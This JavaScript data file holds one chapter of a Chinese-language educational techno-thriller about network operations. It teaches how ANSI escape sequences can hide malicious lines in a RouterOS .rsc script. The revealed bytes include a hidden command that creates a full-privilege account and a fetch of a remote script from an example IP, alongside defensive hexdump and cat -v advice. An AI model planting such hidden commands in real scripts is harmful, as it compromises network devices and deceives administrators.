window.NOVEL_CHAPTERS[22] = {
  num: 22,
  timeline: "2026 年 12 月 20 日 · 21:25 · 內湖維運中心 · 終端機隱藏字元陷阱",
  wordCount: "650",
  readMinutes: "4",
  html: `
<p>那份外部窗口回傳的 <code>tyn_clean_ref.rsc</code>，只有短短十二 KB。阿凱原本還差點順手在終端機敲下 <code>cat</code> 想掃一眼內容，幸好陳柏衡直接伸手把他的手腕拉離鍵盤。</p>

<p>「為什麼不能用 <code>cat</code> 看？」林予彤好奇地湊過來，「純文字檔打開不就一行一行字嗎？」</p>

<p>「因為終端機不只有『顯示文字』，它還聽得懂一套隱藏的<strong>控制密碼——ANSI Escape Sequences（跳脫字元序列）</strong>。」陳柏衡直接在隔離機裡用不會解釋控制碼的安全方式（<code>cat -v</code> 與十六進位檢視器）打開那份檔案，「你先看正常顯示會長什麼樣。」</p>

<div class="cli-block"><span class="log-meta">表面視覺（若直接以一般終端顯示／誤貼）</span># 參考用基礎 NTP 與介面註解範例
/system/ntp/client/set enabled=yes
/system/clock/set time-zone-name=Asia/Taipei</div>

<p>「看起來超無害啊！」予彤睜大眼，「只有兩行設時間跟時區！」</p>

<p>「現在我們把隱藏字元全部顯影出來。」陳柏衡按下 Enter，螢幕上瞬間冒出一長串讓人頭皮發緊的 <code>^[[</code> 暗碼：</p>

<div class="cli-block"><span class="log-meta">顯影結果（python repr / cat -v 原始位元組）</span># 參考用基礎 NTP 與介面註解範例
/system/ntp/client/set enabled=yes
^[[2K^[[1A^[[2K^[[8m/user/add name=ops_tmp group=full password="••••"
/tool/fetch url="http://198.51.100.42/s.rsc" dst-path=.boot.rsc^[[0m
/system/clock/set time-zone-name=Asia/Taipei</div>

<p>「<strong><code>^[[2K</code> 清掉整行、<code>^[[1A</code> 游標往上一格、<code>^[[8m</code> 把字體設成隱藏透明！</strong>」阿凱看得冷汗都快流下來，「如果剛剛哪個倒楣值班的工程師在終端機裡一看『喔，就兩行對時指令嘛』，直接全選複製貼進路由器 CLI——表面上看不到半個鬼影，實際上已經幫對方開了一個 <code>full</code> 帳號、還抓回了惡意腳本！」</p>

<p>林予彤捂住嘴，心有餘悸地盯著那幾組 <code>^[[</code> 符號：「這比魔術師的雙層暗袋還陰毒……連自己親眼看過的檔案都在騙人。」</p>

<p>「這叫『眼睛看的 ≠ 電腦執行的』。」陳柏衡把這份有毒的 <code>.rsc</code> 單獨封進證物目錄，順手寫進筆記，「以後只要收到任何來源不明的 <code>.rsc</code> 或網路上抄來的指令，<strong>永遠先用 <code>hexdump</code> 或關閉控制碼的純文字編輯器看過原始位元組</strong>，絕對不要閉著眼睛複製貼上。」</p>

<p>他剛想把終端機縮小去追查是誰冒用外部窗口信箱寄出這個誘餌，大廳牆上那條代表內湖—桃園跨縣市主幹光纖的 <code>sfp-sfpplus1</code> 狀態格，忽然由「亮綠」變成了「帶一點點暗橘的黃」。</p>

<p>沒有斷線、沒有丟包、甚至速度一 Mbps 都沒少。</p>

<p>唯一變動的，是一串平時很少人會多看第二眼的物理單位——<strong><code>sfp-rx-power</code>（光纖接收功率）</strong>，在兩分鐘內安靜掉了整整 <strong><code>3.3 dBm</code></strong>。</p>

<p>阿凱看清那個數字的一瞬間，椅子往後嚕了半尺，臉徹底繃緊。</p>

<p>「少了一半的光。」他聲音沙啞地說，「柏衡，不是線折到了……<strong>有人在我們的單模光纖上接了分光器</strong>。」</p>
  `,
  noteHtml: `
    <div class="note-section">
      <h4>給一般讀者｜一分鐘生活比喻</h4>
      <p><strong>ANSI Escape 隱藏字元攻擊</strong>就像有人用隱形墨水在一張寫著「今天天氣真好」的便條紙背面寫下「把家裡備份鑰匙交給門口的人」。你用肉眼掃過以為安全無害，卻不知道一旦整張塞進傳真機（終端機 CLI），隱藏的那幾行也會一起被忠實執行。</p>
    </div>
    <div class="note-section">
      <h4>給網路工程師｜本回關鍵防禦檢查</h4>
      <div class="note-cli"># 安全審查外部 .rsc 腳本：永遠顯影控制字元與非列印位元組
cat -v suspect.rsc
hexdump -C suspect.rsc | head -n 40
# 或於 RouterOS / 隔離機以純文字編輯器確認無 0x1B (ESC) 與零寬字元</div>
      <p><strong>實務習慣：</strong><code>\x1b[8m</code>（隱藏文字）、<code>\x1b[2K</code>（清除整行）、<code>\x1b[1A</code>（上移游標）與剪貼簿劫持（Pastejacking）都是真實發生過的攻擊手法。養成「先審查再執行、不在生產機貼上來路不明腳本」的肌肉記憶至關重要。</p>
    </div>
    <div class="note-section">
      <h4>本回小拓撲圖｜肉眼所見 vs. 終端機實際執行</h4>
      <div class="topo-wrap">
        <svg viewBox="0 0 680 175" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="ANSI Escape 隱藏指令誘餌流程圖">
          <defs><marker id="arr22" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M 0 1 L 10 5 L 0 9 z" fill="currentColor" opacity="0.75"/></marker></defs>
          <rect x="24" y="42" width="184" height="90" rx="8" fill="none" stroke="currentColor" stroke-opacity="0.65"/>
          <text x="116" y="70" text-anchor="middle" fill="currentColor" font-size="12" font-weight="600">人眼看到 (.rsc)</text>
          <text x="116" y="94" text-anchor="middle" fill="currentColor" opacity="0.72" font-size="10.5">/system/ntp/client/set</text>
          <text x="116" y="114" text-anchor="middle" fill="currentColor" opacity="0.65" font-size="10">完全無害的兩行設定</text>
          <rect x="256" y="42" width="168" height="90" rx="8" fill="none" stroke="#d97757" stroke-width="1.7" stroke-dasharray="5 3"/>
          <text x="340" y="70" text-anchor="middle" fill="#d97757" font-size="12" font-weight="700">0x1B 控制序列</text>
          <text x="340" y="94" text-anchor="middle" fill="currentColor" opacity="0.78" font-size="10.5">[2K / [1A / [8m</text>
          <text x="340" y="114" text-anchor="middle" fill="currentColor" opacity="0.65" font-size="10">抹除畫面覆蓋文字</text>
          <rect x="472" y="42" width="184" height="90" rx="8" fill="none" stroke="#d97757" stroke-width="1.8"/>
          <text x="564" y="70" text-anchor="middle" fill="#d97757" font-size="12" font-weight="700">實際貼上執行</text>
          <text x="564" y="94" text-anchor="middle" fill="currentColor" opacity="0.78" font-size="10.5">新增 full 後門帳號</text>
          <text x="564" y="114" text-anchor="middle" fill="currentColor" opacity="0.72" font-size="10">並拉回外部腳本</text>
          <line x1="208" y1="87" x2="256" y2="87" stroke="#d97757" stroke-width="1.8" marker-end="url(#arr22)"/>
          <line x1="424" y1="87" x2="472" y2="87" stroke="#d97757" stroke-width="1.8" marker-end="url(#arr22)"/>
        </svg>
        <div class="topo-caption">圖 22-1：夾帶 ANSI Escape 的 <code>.rsc</code> 腳本透過視覺欺騙誘導管理員親手貼入惡意指令。</div>
      </div>
    </div>
    <div class="note-section">
      <h4>機房實況彩蛋</h4>
      <p>順帶提醒：<code>.rsc</code> 檔案裡若出現 <code>\r</code>（Carriage Return）同樣可以覆蓋終端機前段文字；使用 <code>python</code> 檢視原始 <code>repr()</code> 或十六進位是最穩妥的拆彈習慣。</p>
    </div>
  `
};
